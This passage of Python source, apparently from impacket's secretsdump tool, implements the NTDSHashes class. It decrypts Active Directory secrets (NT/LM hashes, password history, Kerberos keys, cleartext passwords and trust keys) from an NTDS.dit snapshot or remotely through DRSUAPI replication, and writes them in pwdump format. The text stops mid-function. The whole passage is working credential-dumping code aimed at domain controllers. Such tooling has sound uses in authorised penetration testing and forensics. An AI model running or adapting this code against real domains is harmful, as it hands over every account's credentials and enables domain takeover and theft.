                        keyValue = propertyValueBuffer[keyDataNew['KeyOffset']:][:keyDataNew['KeyLength']]

                        if  keyDataNew['KeyType'] in self.KERBEROS_TYPE:
                            answer =  "%s:%s:%s" % (userName, self.KERBEROS_TYPE[keyDataNew['KeyType']],hexlify(keyValue).decode('utf-8'))
                        else:
                            answer =  "%s:%s:%s" % (userName, hex(keyDataNew['KeyType']),hexlify(keyValue).decode('utf-8'))
                        # We're just storing the keys, not printing them, to make the output more readable
                        # This is kind of ugly... but it's what I came up with tonight to get an ordered
                        # set :P. Better ideas welcomed ;)
                        self.__kerberosKeys[answer] = None
                        if keysFile is not None:
                            self.__writeOutput(keysFile, answer + '\n')
                elif userProperty['PropertyName'].decode('utf-16le') == 'Primary:CLEARTEXT':
                    # [MS-SAMR] 3.1.1.8.11.5 Primary:CLEARTEXT Property
                    # This credential type is the cleartext password. The value format is the UTF-16 encoded cleartext password.
                    try:
                        answer = "%s:CLEARTEXT:%s" % (userName, unhexlify(userProperty['PropertyValue']).decode('utf-16le'))
                    except UnicodeDecodeError:
                        # This could be because we're decoding a machine password. Printing it hex
                        answer = "%s:CLEARTEXT:0x%s" % (userName, userProperty['PropertyValue'].decode('utf-8'))

                    self.__clearTextPwds[answer] = None
                    if clearTextFile is not None:
                        self.__writeOutput(clearTextFile, answer + '\n')

            if clearTextFile is not None:
                clearTextFile.flush()
            if keysFile is not None:
                keysFile.flush()

        LOG.debug('Leaving NTDSHashes.__decryptSupplementalInfo')

    def __decryptHash(self, record, prefixTable=None, outputFile=None):
        LOG.debug('Entering NTDSHashes.__decryptHash')
        if self.__useVSSMethod is True or self.__remoteSSMethodWMINTDS is True:
            LOG.debug('Decrypting hash for user: %s' % record[self.NAME_TO_INTERNAL['name']])

            sid = SAMR_RPC_SID(unhexlify(record[self.NAME_TO_INTERNAL['objectSid']]))
            rid = sid.formatCanonical().split('-')[-1]

            if record[self.NAME_TO_INTERNAL['dBCSPwd']] is not None:
                encryptedLMHash = self.CRYPTED_HASH(unhexlify(record[self.NAME_TO_INTERNAL['dBCSPwd']]))
                if encryptedLMHash['Header'][:4] == b'\x13\x00\x00\x00':
                    # Win2016 TP4 decryption is different
                    encryptedLMHash = self.CRYPTED_HASHW16(unhexlify(record[self.NAME_TO_INTERNAL['dBCSPwd']]))
                    tmpLMHash = self.__cryptoCommon.decryptAES(self.__getPekFromHeader(encryptedLMHash['Header']),
                                                               encryptedLMHash['EncryptedHash'][:16],
                                                               encryptedLMHash['KeyMaterial'])
                else:
                    tmpLMHash = self.__removeRC4Layer(encryptedLMHash)
                LMHash = self.__removeDESLayer(tmpLMHash, rid)
            else:
                LMHash = ntlm.LMOWFv1('', '')

            if record[self.NAME_TO_INTERNAL['unicodePwd']] is not None:
                encryptedNTHash = self.CRYPTED_HASH(unhexlify(record[self.NAME_TO_INTERNAL['unicodePwd']]))
                if encryptedNTHash['Header'][:4] == b'\x13\x00\x00\x00':
                    # Win2016 TP4 decryption is different
                    encryptedNTHash = self.CRYPTED_HASHW16(unhexlify(record[self.NAME_TO_INTERNAL['unicodePwd']]))
                    tmpNTHash = self.__cryptoCommon.decryptAES(self.__getPekFromHeader(encryptedNTHash['Header']),
                                                               encryptedNTHash['EncryptedHash'][:16],
                                                               encryptedNTHash['KeyMaterial'])
                else:
                    tmpNTHash = self.__removeRC4Layer(encryptedNTHash)
                NTHash = self.__removeDESLayer(tmpNTHash, rid)
            else:
                NTHash = ntlm.NTOWFv1('', '')

            if record[self.NAME_TO_INTERNAL['userPrincipalName']] is not None:
                domain = record[self.NAME_TO_INTERNAL['userPrincipalName']].split('@')[-1]
                userName = '%s\\%s' % (domain, record[self.NAME_TO_INTERNAL['sAMAccountName']])
            else:
                userName = '%s' % record[self.NAME_TO_INTERNAL['sAMAccountName']]

            if self.__printUserStatus is True:
                # Enabled / disabled users
                if record[self.NAME_TO_INTERNAL['userAccountControl']] is not None:
                    if '{0:08b}'.format(record[self.NAME_TO_INTERNAL['userAccountControl']])[-2:-1] == '1':
                        userAccountStatus = 'Disabled'
                    elif '{0:08b}'.format(record[self.NAME_TO_INTERNAL['userAccountControl']])[-2:-1] == '0':
                        userAccountStatus = 'Enabled'
                else:
                    userAccountStatus = 'N/A'

            if record[self.NAME_TO_INTERNAL['pwdLastSet']] is not None:
                pwdLastSet = self.__fileTimeToDateTime(record[self.NAME_TO_INTERNAL['pwdLastSet']])
            else:
                pwdLastSet = 'N/A'

            answer = "%s:%s:%s:%s:::" % (userName, rid, hexlify(LMHash).decode('utf-8'), hexlify(NTHash).decode('utf-8'))
            if self.__pwdLastSet is True:
                answer = "%s (pwdLastSet=%s)" % (answer, pwdLastSet)
            if self.__printUserStatus is True:
                answer = "%s (status=%s)" % (answer, userAccountStatus)

            self.__perSecretCallback(NTDSHashes.SECRET_TYPE.NTDS, answer)

            if outputFile is not None:
                self.__writeOutput(outputFile, answer + '\n')

            if self.__history:
                LMHistory = []
                NTHistory = []
                if record[self.NAME_TO_INTERNAL['lmPwdHistory']] is not None:
                    encryptedLMHistory = self.CRYPTED_HISTORY(unhexlify(record[self.NAME_TO_INTERNAL['lmPwdHistory']]))
                    tmpLMHistory = self.__removeRC4Layer(encryptedLMHistory)
                    for i in range(0, len(tmpLMHistory) // 16):
                        LMHash = self.__removeDESLayer(tmpLMHistory[i * 16:(i + 1) * 16], rid)
                        LMHistory.append(LMHash)

                if record[self.NAME_TO_INTERNAL['ntPwdHistory']] is not None:
                    encryptedNTHistory = self.CRYPTED_HISTORY(unhexlify(record[self.NAME_TO_INTERNAL['ntPwdHistory']]))

                    if encryptedNTHistory['Header'][:4] == b'\x13\x00\x00\x00':
                        # Win2016 TP4 decryption is different
                        encryptedNTHistory = self.CRYPTED_HASHW16(
                            unhexlify(record[self.NAME_TO_INTERNAL['ntPwdHistory']]))
                        tmpNTHistory = self.__cryptoCommon.decryptAES(self.__getPekFromHeader(encryptedNTHistory['Header']),
                                                                      encryptedNTHistory['EncryptedHash'],
                                                                      encryptedNTHistory['KeyMaterial'])
                    else:
                        tmpNTHistory = self.__removeRC4Layer(encryptedNTHistory)

                    for i in range(0, len(tmpNTHistory) // 16):
                        NTHash = self.__removeDESLayer(tmpNTHistory[i * 16:(i + 1) * 16], rid)
                        NTHistory.append(NTHash)

                for i, (LMHash, NTHash) in enumerate(
                        map(lambda l, n: (l, n) if l else ('', n), LMHistory[1:], NTHistory[1:])):
                    if self.__noLMHash:
                        lmhash = hexlify(ntlm.LMOWFv1('', ''))
                    else:
                        lmhash = hexlify(LMHash)

                    answer = "%s_history%d:%s:%s:%s:::" % (userName, i, rid, lmhash.decode('utf-8'),
                                                           hexlify(NTHash).decode('utf-8'))
                    if outputFile is not None:
                        self.__writeOutput(outputFile, answer + '\n')
                    self.__perSecretCallback(NTDSHashes.SECRET_TYPE.NTDS, answer)
        else:
            replyVersion = 'V%d' %record['pdwOutVersion']
            LOG.debug('Decrypting hash for user: %s' % record['pmsgOut'][replyVersion]['pNC']['StringName'][:-1])
            domain = None
            if self.__history:
                LMHistory = []
                NTHistory = []

            rid = unpack('<L', record['pmsgOut'][replyVersion]['pObjects']['Entinf']['pName']['Sid'][-4:])[0]

            for attr in record['pmsgOut'][replyVersion]['pObjects']['Entinf']['AttrBlock']['pAttr']:
                try:
                    attId = drsuapi.OidFromAttid(prefixTable, attr['attrTyp'])
                    LOOKUP_TABLE = self.ATTRTYP_TO_ATTID
                except Exception as e:
                    LOG.debug('Failed to execute OidFromAttid with error %s, fallbacking to fixed table' % e)
                    LOG.debug('Exception', exc_info=True)
                    # Fallbacking to fixed table and hope for the best
                    attId = attr['attrTyp']
                    LOOKUP_TABLE = self.NAME_TO_ATTRTYP

                if attId == LOOKUP_TABLE['dBCSPwd']:
                    if attr['AttrVal']['valCount'] > 0:
                        encrypteddBCSPwd = b''.join(attr['AttrVal']['pAVal'][0]['pVal'])
                        encryptedLMHash = drsuapi.DecryptAttributeValue(self.__remoteOps.getDrsr(), encrypteddBCSPwd)
                        LMHash = drsuapi.removeDESLayer(encryptedLMHash, rid)
                    else:
                        LMHash = ntlm.LMOWFv1('', '')
                elif attId == LOOKUP_TABLE['unicodePwd']:
                    if attr['AttrVal']['valCount'] > 0:
                        encryptedUnicodePwd = b''.join(attr['AttrVal']['pAVal'][0]['pVal'])
                        encryptedNTHash = drsuapi.DecryptAttributeValue(self.__remoteOps.getDrsr(), encryptedUnicodePwd)
                        NTHash = drsuapi.removeDESLayer(encryptedNTHash, rid)
                    else:
                        NTHash = ntlm.NTOWFv1('', '')
                elif attId == LOOKUP_TABLE['userPrincipalName']:
                    if attr['AttrVal']['valCount'] > 0:
                        try:
                            domain = b''.join(attr['AttrVal']['pAVal'][0]['pVal']).decode('utf-16le').split('@')[-1]
                        except:
                            domain = None
                    else:
                        domain = None
                elif attId == LOOKUP_TABLE['sAMAccountName']:
                    if attr['AttrVal']['valCount'] > 0:
                        try:
                            userName = b''.join(attr['AttrVal']['pAVal'][0]['pVal']).decode('utf-16le')
                        except:
                            LOG.error('Cannot get sAMAccountName for %s' % record['pmsgOut'][replyVersion]['pNC']['StringName'][:-1])
                            userName = 'unknown'
                    else:
                        LOG.error('Cannot get sAMAccountName for %s' % record['pmsgOut'][replyVersion]['pNC']['StringName'][:-1])
                        userName = 'unknown'
                elif attId == LOOKUP_TABLE['objectSid']:
                    if attr['AttrVal']['valCount'] > 0:
                        objectSid = b''.join(attr['AttrVal']['pAVal'][0]['pVal'])
                    else:
                        LOG.error('Cannot get objectSid for %s' % record['pmsgOut'][replyVersion]['pNC']['StringName'][:-1])
                        objectSid = rid
                elif attId == LOOKUP_TABLE['pwdLastSet']:
                    if attr['AttrVal']['valCount'] > 0:
                        try:
                            pwdLastSet = self.__fileTimeToDateTime(unpack('<Q', b''.join(attr['AttrVal']['pAVal'][0]['pVal']))[0])
                        except:
                            LOG.error('Cannot get pwdLastSet for %s' % record['pmsgOut'][replyVersion]['pNC']['StringName'][:-1])
                            pwdLastSet = 'N/A'
                elif self.__printUserStatus and attId == LOOKUP_TABLE['userAccountControl']:
                    if attr['AttrVal']['valCount'] > 0:
                        if (unpack('<L', b''.join(attr['AttrVal']['pAVal'][0]['pVal']))[0]) & samr.UF_ACCOUNTDISABLE:
                            userAccountStatus = 'Disabled'
                        else:
                            userAccountStatus = 'Enabled'
                    else:
                        userAccountStatus = 'N/A'

                if self.__history:
                    if attId == LOOKUP_TABLE['lmPwdHistory']:
                        if attr['AttrVal']['valCount'] > 0:
                            encryptedLMHistory = b''.join(attr['AttrVal']['pAVal'][0]['pVal'])
                            tmpLMHistory = drsuapi.DecryptAttributeValue(self.__remoteOps.getDrsr(), encryptedLMHistory)
                            for i in range(0, len(tmpLMHistory) // 16):
                                LMHashHistory = drsuapi.removeDESLayer(tmpLMHistory[i * 16:(i + 1) * 16], rid)
                                LMHistory.append(LMHashHistory)
                        else:
                            LOG.debug('No lmPwdHistory for user %s' % record['pmsgOut'][replyVersion]['pNC']['StringName'][:-1])
                    elif attId == LOOKUP_TABLE['ntPwdHistory']:
                        if attr['AttrVal']['valCount'] > 0:
                            encryptedNTHistory = b''.join(attr['AttrVal']['pAVal'][0]['pVal'])
                            tmpNTHistory = drsuapi.DecryptAttributeValue(self.__remoteOps.getDrsr(), encryptedNTHistory)
                            for i in range(0, len(tmpNTHistory) // 16):
                                NTHashHistory = drsuapi.removeDESLayer(tmpNTHistory[i * 16:(i + 1) * 16], rid)
                                NTHistory.append(NTHashHistory)
                        else:
                            LOG.debug('No ntPwdHistory for user %s' % record['pmsgOut'][replyVersion]['pNC']['StringName'][:-1])

            if domain is not None:
                userName = '%s\\%s' % (domain, userName)

            answer = "%s:%s:%s:%s:::" % (userName, rid, hexlify(LMHash).decode('utf-8'), hexlify(NTHash).decode('utf-8'))
            if self.__pwdLastSet is True:
                answer = "%s (pwdLastSet=%s)" % (answer, pwdLastSet)
            if self.__printUserStatus is True:
                answer = "%s (status=%s)" % (answer, userAccountStatus)
            self.__perSecretCallback(NTDSHashes.SECRET_TYPE.NTDS, answer)

            if outputFile is not None:
                self.__writeOutput(outputFile, answer + '\n')

            if self.__history:
                for i, (LMHashHistory, NTHashHistory) in enumerate(
                        map(lambda l, n: (l, n) if l else ('', n), LMHistory[1:], NTHistory[1:])):
                    if self.__noLMHash:
                        lmhash = hexlify(ntlm.LMOWFv1('', ''))
                    else:
                        lmhash = hexlify(LMHashHistory)

                    answer = "%s_history%d:%s:%s:%s:::" % (userName, i, rid, lmhash.decode('utf-8'),
                                                           hexlify(NTHashHistory).decode('utf-8'))
                    self.__perSecretCallback(NTDSHashes.SECRET_TYPE.NTDS, answer)
                    if outputFile is not None:
                        self.__writeOutput(outputFile, answer + '\n')

        if outputFile is not None:
            outputFile.flush()

        LOG.debug('Leaving NTDSHashes.__decryptHash')

    def __decryptTrustAuthBlob(self, hexValue):
        # trustAuth* are secret octet attributes encrypted with the PEK, like supplementalCredentials.
        blob = unhexlify(hexValue)
        if len(blob) <= 24:
            return None
        cipherText = self.CRYPTED_BLOB(blob)
        if cipherText['Header'][:4] == b'\x13\x00\x00\x00':
            plainText = self.__cryptoCommon.decryptAES(self.__getPekFromHeader(cipherText['Header']),
                                                       cipherText['EncryptedHash'][4:], cipherText['KeyMaterial'])
        else:
            plainText = self.__removeRC4Layer(cipherText)
        return plainText

    def __getLocalDomainFlatNameOffline(self, domain):
        # Local domain NetBIOS/flat name from the crossRef (Partitions container) whose dnsRoot
        # matches the local domain FQDN. Lets the offline outgoing salt use the authoritative flat
        # name instead of the FQDN label. Returns None if not found (caller falls back).
        try:
            cursor = self.__ESEDB.openTable('datatable')
        except Exception:
            return None
        filterTables = {
            self.NAME_TO_INTERNAL['nETBIOSName']: 1,
            self.NAME_TO_INTERNAL['dnsRoot']: 1,
        }
        while True:
            try:
                record = self.__ESEDB.getNextRow(cursor, filter_tables=filterTables)
            except Exception:
                continue
            if record is None:
                break
            netbios = record.get(self.NAME_TO_INTERNAL['nETBIOSName'])
            if not netbios:
                continue
            dnsRoot = record.get(self.NAME_TO_INTERNAL['dnsRoot'])
            roots = dnsRoot if isinstance(dnsRoot, (list, tuple)) else [dnsRoot]
            if any(r and str(r).lower() == domain.lower() for r in roots):
                return netbios
        return None

    def __dumpTrustKeysOffline(self, outputFile=None):
        # Offline (VSS / local .dit) trusted domain key dump. Scans the datatable for
        # trustedDomain objects and derives the inter-realm Kerberos keys from trustAuth*.
        domain = self.__domainFQDN
        if not domain and self.__securityHive is not None:
            domain = _getDomainFQDNFromSecurityHive(self.__securityHive)
            if domain:
                LOG.debug('Derived local domain FQDN from SECURITY hive: %s' % domain)
        if not domain:
            LOG.error('Cannot derive trust keys offline without the local domain FQDN: pass it explicitly '
                      '(e.g. -just-trust-keys a.local/@LOCAL) or supply -security so it can be read from the hive')
            return
        self.__domainFQDN = domain
        localFlat = self.__getLocalDomainFlatNameOffline(domain)
        LOG.info('Searching NTDS.dit for trusted domain objects')
        cursor = self.__ESEDB.openTable('datatable')
        filterTables = {
            self.NAME_TO_INTERNAL['trustPartner']: 1,
            self.NAME_TO_INTERNAL['flatName']: 1,
            self.NAME_TO_INTERNAL['trustAuthIncoming']: 1,
            self.NAME_TO_INTERNAL['trustAuthOutgoing']: 1,
        }
        count = 0
        while True:
            try:
                record = self.__ESEDB.getNextRow(cursor, filter_tables=filterTables)
            except Exception:
                LOG.error('Error while calling getNextRow() for trust scan, trying the next one')
                continue
            if record is None:
                break
            partner = record[self.NAME_TO_INTERNAL['trustPartner']]
            if partner is None:
                continue
            # Authoritative partner flat name from the trustedDomain object (local flat name from the crossRef, read above).
            partnerFlat = record.get(self.NAME_TO_INTERNAL['flatName'])
            for col, isIncoming in ((self.NAME_TO_INTERNAL['trustAuthIncoming'], True),
                                    (self.NAME_TO_INTERNAL['trustAuthOutgoing'], False)):
                value = record[col]
                if value is None:
                    continue
                try:
                    plainText = self.__decryptTrustAuthBlob(value)
                    if plainText is None:
                        continue
                    currentSecret, previousSecret = _parse_trust_auth_info(plainText)
                    if not currentSecret:
                        continue
                except Exception:
                    LOG.debug('Exception', exc_info=True)
                    continue
                for line in _format_trust_secrets(partner, currentSecret, self.__domainFQDN, isIncoming, justNTLM=self.__justNTLM, partnerFlat=partnerFlat, localFlat=localFlat):
                    self.__perSecretCallback(NTDSHashes.SECRET_TYPE.NTDS, line)
                    if outputFile is not None:
                        self.__writeOutput(outputFile, line + '\n')
                    count += 1
                if previousSecret and self.__history:
                    for line in _format_trust_secrets(partner, previousSecret, self.__domainFQDN, isIncoming, previous=True, justNTLM=self.__justNTLM, partnerFlat=partnerFlat, localFlat=localFlat):
                        self.__perSecretCallback(NTDSHashes.SECRET_TYPE.NTDS, line)
                        if outputFile is not None:
                            self.__writeOutput(outputFile, line + '\n')
                        count += 1
        if outputFile is not None:
            outputFile.flush()
        LOG.info('Dumped keys for trusted domain object(s) (%d secret line(s))' % count)

    def __dumpTrustKeysOnline(self, outputFile=None):
        # Online (DRSUAPI) trusted domain key dump. Discovery is over LSARPC, then each
        # trustedDomain object is replicated and its trustAuth* attributes are decrypted.
        if self.__remoteOps is None:
            return
        domain = self.__domainFQDN
        if not domain:
            try:
                domain = self.__remoteOps.getMachineNameAndDomain()[1]
            except Exception:
                domain = None
        if not domain:
            LOG.error('Cannot derive trust keys without the local domain FQDN (-trust-keys needs it)')
            return
        baseDN = ','.join('DC=%s' % p for p in domain.split('.'))
        try:
            trusts = self.__remoteOps.enumTrustedDomains()
        except Exception as e:
            LOG.error('Failed to enumerate trusted domains over LSARPC: %s' % str(e))
            return
        if not trusts:
            LOG.info('No trusted domain found')
            return
        LOG.info('Dumping trust keys for %d trusted domain(s)' % len(trusts))
        localFlat = None
        try:
            localFlat = self.__remoteOps.getLocalDomainFlatName()
        except Exception:
            LOG.debug('Could not query the local domain flat name; the outgoing trust account key will be omitted', exc_info=True)
        drsr = self.__remoteOps.getDrsr()
        for partner, partnerFlat in trusts:
            try:
                self.__dumpTrustKeyOnlineOne(partner, partnerFlat, localFlat, baseDN, domain, drsr, outputFile=outputFile)
            except Exception as e:
                LOG.debug('Exception', exc_info=True)
                LOG.error('Failed to dump trust %s: %s' % (partner, str(e)))
        if outputFile is not None:
            outputFile.flush()

    def __dumpTrustKeyOnlineOne(self, partner, partnerFlat, localFlat, baseDN, domain, drsr, outputFile=None):
        # Resolve the TDO object DN to its GUID with DRSCrackNames (no LDAP).
        dn = 'CN=%s,CN=System,%s' % (partner, baseDN)
        cracked = self.__remoteOps.DRSCrackNames(drsuapi.DS_NAME_FORMAT.DS_FQDN_1779_NAME,
                                                 drsuapi.DS_NAME_FORMAT.DS_UNIQUE_ID_NAME, name=dn)
        result = cracked['pmsgOut']['V1']['pResult']
        if result['cItems'] != 1 or result['rItems'][0]['status'] != 0:
            LOG.error('DRSCrackNames could not resolve %s' % dn)
            return
        tdoGuid = result['rItems'][0]['pName'][:-1].strip('{}')

        record = self.__remoteOps.DRSGetTrustedDomain(tdoGuid)
        # DRSGetTrustedDomain/DRSCrackNames connect the DRS handle lazily. Re-fetch it here so
        # DecryptAttributeValue gets a live handle even when the account enumeration was skipped
        # (-just-trust-keys), where getDrsr() returned None before the first DRS call.
        drsr = self.__remoteOps.getDrsr()
        reply = 'V%d' % record['pdwOutVersion']
        if record['pmsgOut'][reply]['cNumObjects'] == 0:
            LOG.error('No object replicated for %s' % partner)
            return

        prefixTable = record['pmsgOut'][reply]['PrefixTableSrc']['pPrefixEntry']
        incoming = outgoing = None
        for attr in record['pmsgOut'][reply]['pObjects']['Entinf']['AttrBlock']['pAttr']:
            try:
                attId = drsuapi.OidFromAttid(prefixTable, attr['attrTyp'])
                lookup = TRUST_ATTRTYP_TO_ATTID
            except Exception:
                attId = attr['attrTyp']
                lookup = TRUST_NAME_TO_ATTRTYP

            # A one-way trust still carries the opposite direction's attribute with an empty
            # key struct that fails to parse: skip those silently.
            if attId == lookup['trustAuthIncoming'] and attr['AttrVal']['valCount'] > 0:
                try:
                    enc = b''.join(attr['AttrVal']['pAVal'][0]['pVal'])
                    incoming = _parse_trust_auth_info(drsuapi.DecryptAttributeValue(drsr, enc))
                except Exception:
                    incoming = None
            elif attId == lookup['trustAuthOutgoing'] and attr['AttrVal']['valCount'] > 0:
                try:
                    enc = b''.join(attr['AttrVal']['pAVal'][0]['pVal'])
                    outgoing = _parse_trust_auth_info(drsuapi.DecryptAttributeValue(drsr, enc))
                except Exception:
                    outgoing = None

        for parsed, isIncoming in ((incoming, True), (outgoing, False)):
            if not parsed:
                continue
            currentSecret, previousSecret = parsed
            if currentSecret:
                for line in _format_trust_secrets(partner, currentSecret, domain, isIncoming, justNTLM=self.__justNTLM, partnerFlat=partnerFlat, localFlat=localFlat):
                    self.__perSecretCallback(NTDSHashes.SECRET_TYPE.NTDS, line)
                    if outputFile is not None:
                        self.__writeOutput(outputFile, line + '\n')
            if previousSecret and self.__history:
                for line in _format_trust_secrets(partner, previousSecret, domain, isIncoming, previous=True, justNTLM=self.__justNTLM, partnerFlat=partnerFlat, localFlat=localFlat):
                    self.__perSecretCallback(NTDSHashes.SECRET_TYPE.NTDS, line)
                    if outputFile is not None:
                        self.__writeOutput(outputFile, line + '\n')

    def dump(self):
        hashesOutputFile = None
        keysOutputFile = None
        clearTextOutputFile = None
        trustOutputFile = None
        skipUsers = []

        if self.__skipUser:
            if os.path.isfile(self.__skipUser):
                f = open(self.__skipUser, 'r')
                skipUsers = [ line.strip() for line in f ]
                f.close()
            else:
                skipUsers = self.__skipUser.split(',')
        
        if self.__useVSSMethod is True or self.__remoteSSMethodWMINTDS is True:
            if self.__NTDS is None:
                # No NTDS.dit file provided and were asked to use VSS or Shadow Snapshot Method via WMI
                return
        else:
            if self.__NTDS is None:
                # DRSUAPI method, checking whether target is a DC
                try:
                    if self.__remoteOps is not None:
                        try:
                            self.__remoteOps.connectSamr(self.__remoteOps.getMachineNameAndDomain()[1])
                        except:
                            if os.getenv('KRB5CCNAME') is not None and (self.__justUser is not None or self.__ldapFilter is not None):
                                # RemoteOperations failed. That might be because there was no way to log into the
                                # target system. We just have a last resort. Hope we have tickets cached and that they
                                # will work
                                pass
                            else:
                                raise
                    else:
                        raise Exception('No remote Operations available')
                except Exception as e:
                    LOG.debug('Exiting NTDSHashes.dump() because %s' % e)
                    # Target's not a DC
                    return

        try:
            # Let's check if we need to save results in a file
            if self.__outputFileName is not None:
                LOG.debug('Saving output to %s' % self.__outputFileName)
                # We have to export. Are we resuming a session?
                if self.__resumeSession.hasResumeData():
                    mode = 'a+'
                else:
                    mode = 'w+'
                hashesOutputFile = openFile(self.__outputFileName+'.ntds',mode)
                if self.__justNTLM is False:
                    keysOutputFile = openFile(self.__outputFileName+'.ntds.kerberos',mode)
                    clearTextOutputFile = openFile(self.__outputFileName+'.ntds.cleartext',mode)
                if self.__trustKeys:
                    # Trust keys are not account secrets and do not follow the pwdump line
                    # format, so they get their own file to keep .ntds parseable.
                    trustOutputFile = openFile(self.__outputFileName+'.ntds.trustkeys',mode)

            if not self.__justTrustKeys:
                LOG.info('Dumping Domain Credentials (domain\\uid:rid:lmhash:nthash)')
            if self.__useVSSMethod or self.__remoteSSMethodWMINTDS:
                # We start getting rows from the table aiming at reaching
                # the pekList. If we find users records we stored them
                # in a temp list for later process.
                self.__getPek()
                if self.__PEK is not None:
                    if not self.__justTrustKeys:
                        LOG.info('Reading and decrypting hashes from %s ' % self.__NTDS)
                    # First of all, if we have users already cached, let's decrypt their hashes
                    for record in ([] if self.__justTrustKeys else self.__tmpUsers):
                        try:
                            self.__decryptHash(record, outputFile=hashesOutputFile)
                            if self.__justNTLM is False:
                                self.__decryptSupplementalInfo(record, None, keysOutputFile, clearTextOutputFile)
                        except Exception as e:
                            if isinstance(e, self.MissingPekIndex):
                                try:
                                    LOG.warning("Skipping row for user %s: %s" %
                                                (record[self.NAME_TO_INTERNAL['name']], e))
                                except:
                                    LOG.warning("Skipping row: %s" % e)
                                continue
                            LOG.debug('Exception', exc_info=True)
                            try:
                                LOG.error(
                                    "Error while processing row for user %s" % record[self.NAME_TO_INTERNAL['name']])
                                LOG.error(str(e))
                                pass
                            except:
                                LOG.error("Error while processing row!")
                                LOG.error(str(e))
                                pass

                    # Now let's keep moving through the NTDS file and decrypting what we find
                    while not self.__justTrustKeys:
                        try:
                            record = self.__ESEDB.getNextRow(self.__cursor, filter_tables=self.__filter_tables_usersecret)
                        except:
                            LOG.error('Error while calling getNextRow(), trying the next one')
                            continue

                        if record is None:
                            break
                        try:
                            if self.__isLocalDomainAccount(record):
                                self.__decryptHash(record, outputFile=hashesOutputFile)
                                if self.__justNTLM is False:
                                    self.__decryptSupplementalInfo(record, None, keysOutputFile, clearTextOutputFile)
                        except Exception as e:
                            if isinstance(e, self.MissingPekIndex):
                                try:
                                    LOG.warning("Skipping row for user %s: %s" %
                                                (record[self.NAME_TO_INTERNAL['name']], e))
                                except:
                                    LOG.warning("Skipping row: %s" % e)
                                continue
                            LOG.debug('Exception', exc_info=True)
                            try:
                                LOG.error(
                                    "Error while processing row for user %s" % record[self.NAME_TO_INTERNAL['name']])
                                LOG.error(str(e))
                                pass
                            except:
                                LOG.error("Error while processing row!")
                                LOG.error(str(e))
                                pass

                    if self.__trustKeys:
                        try:
                            self.__dumpTrustKeysOffline(outputFile=trustOutputFile)
                        except Exception as e:
                            LOG.debug('Exception', exc_info=True)
                            LOG.error('Trusted domain key dump failed: %s' % str(e))
            elif not self.__justTrustKeys:
                LOG.info('Using the DRSUAPI method to get NTDS.DIT secrets')
                status = STATUS_MORE_ENTRIES
                enumerationContext = 0
                lookupBySid = True

                # Do we have to resume from a previously saved session?
                if self.__resumeSession.hasResumeData():
                    resumeSid = self.__resumeSession.getResumeData()
                    LOG.info('Resuming from SID %s, be patient' % resumeSid)
                else:
                    resumeSid = None
                    # We do not create a resume file when asking for individual users
                    if self.__justUser is None and self.__ldapFilter is None:
                        self.__resumeSession.beginTransaction()

                if self.__justUser is not None:
                    # Depending on the input received, we need to change the formatOffered before calling
                    # DRSCrackNames.
                    # There are some instances when you call -just-dc-user and you receive ERROR_DS_NAME_ERROR_NOT_UNIQUE
                    # That's because we don't specify the domain for the user (and there might be duplicates)
                    # Always remember that if you specify a domain, you should specify the NetBIOS domain name,
                    # not the FQDN. Just for this time. It's confusing I know, but that's how this API works.
                    if self.__justUser.find('\\') >=0 or self.__justUser.find('/') >= 0:
                        self.__justUser = self.__justUser.replace('/','\\')
                        formatOffered = drsuapi.DS_NAME_FORMAT.DS_NT4_ACCOUNT_NAME
                    else:
                        formatOffered = drsuapi.DS_NT4_ACCOUNT_NAME_SANS_DOMAIN

                    crackedName = self.__remoteOps.DRSCrackNames(formatOffered,
                                                                 drsuapi.DS_NAME_FORMAT.DS_UNIQUE_ID_NAME,
                                                                 name=self.__justUser)

                    if crackedName['pmsgOut']['V1']['pResult']['cItems'] == 1:
                        if crackedName['pmsgOut']['V1']['pResult']['rItems'][0]['status'] != 0:
                            raise Exception("%s: %s" % system_errors.ERROR_MESSAGES[
                                0x2114 + crackedName['pmsgOut']['V1']['pResult']['rItems'][0]['status']])

                        userRecord = self.__remoteOps.DRSGetNCChangesGuid(crackedName['pmsgOut']['V1']['pResult']['rItems'][0]['pName'][:-1])
                        #userRecord.dump()
                        replyVersion = 'V%d' % userRecord['pdwOutVersion']
                        if userRecord['pmsgOut'][replyVersion]['cNumObjects'] == 0:
                            raise Exception('DRSGetNCChanges didn\'t return any object!')
                    else:
                        LOG.warning('DRSCrackNames returned %d items for user %s, skipping' % (
                        crackedName['pmsgOut']['V1']['pResult']['cItems'], self.__justUser))
                    try:
                        self.__decryptHash(userRecord,
                                           userRecord['pmsgOut'][replyVersion]['PrefixTableSrc']['pPrefixEntry'],
                                           hashesOutputFile)
                        if self.__justNTLM is False:
                            self.__decryptSupplementalInfo(userRecord, userRecord['pmsgOut'][replyVersion]['PrefixTableSrc'][
                                'pPrefixEntry'], keysOutputFile, clearTextOutputFile)

                    except Exception as e:
                        LOG.error("Error while processing user!")
                        LOG.debug("Exception", exc_info=True)
                        LOG.error(str(e))
                elif self.__ldapFilter is not None:
                    resp = self.__remoteOps.getDomainUsersLDAP(self.__ldapFilter)
                    formatOffered = drsuapi.DS_NAME_FORMAT.DS_NT4_ACCOUNT_NAME
                    for (user, userSid) in resp:

                        # Try to lookup by SID, but fallback to DSCrackNames for GUID lookups otherwise
                        if lookupBySid:
                            try:
                                userRecord = self.__remoteOps.DRSGetNCChangesSid(userSid)
                            except drsuapi.DCERPCSessionError as e:
                                LOG.debug("SID lookup unsuccessful, falling back to DRSCrackNames/GUID lookups")
                                lookupBySid = False

                        # We may need to run the above request again if it failed so this can't be an else
                        if not lookupBySid:
                            crackedName = self.__remoteOps.DRSCrackNames(formatOffered,
                                                                         drsuapi.DS_NAME_FORMAT.DS_UNIQUE_ID_NAME,
                                                                         name=user)

                            if crackedName['pmsgOut']['V1']['pResult']['cItems'] == 1:
                                if crackedName['pmsgOut']['V1']['pResult']['rItems'][0]['status'] != 0:
                                    raise Exception("%s: %s" % system_errors.ERROR_MESSAGES[
                                        0x2114 + crackedName['pmsgOut']['V1']['pResult']['rItems'][0]['status']])

                                userRecord = self.__remoteOps.DRSGetNCChangesGuid(crackedName['pmsgOut']['V1']['pResult']['rItems'][0]['pName'][:-1])
                            else:
                                LOG.warning('DRSCrackNames returned %d items for user %s, skipping' % (
                                            crackedName['pmsgOut']['V1']['pResult']['cItems'], user)
                                )
                        #userRecord.dump()
                        replyVersion = 'V%d' % userRecord['pdwOutVersion']
                        if userRecord['pmsgOut'][replyVersion]['cNumObjects'] == 0:
                            raise Exception('DRSGetNCChanges didn\'t return any object!')

                        try:
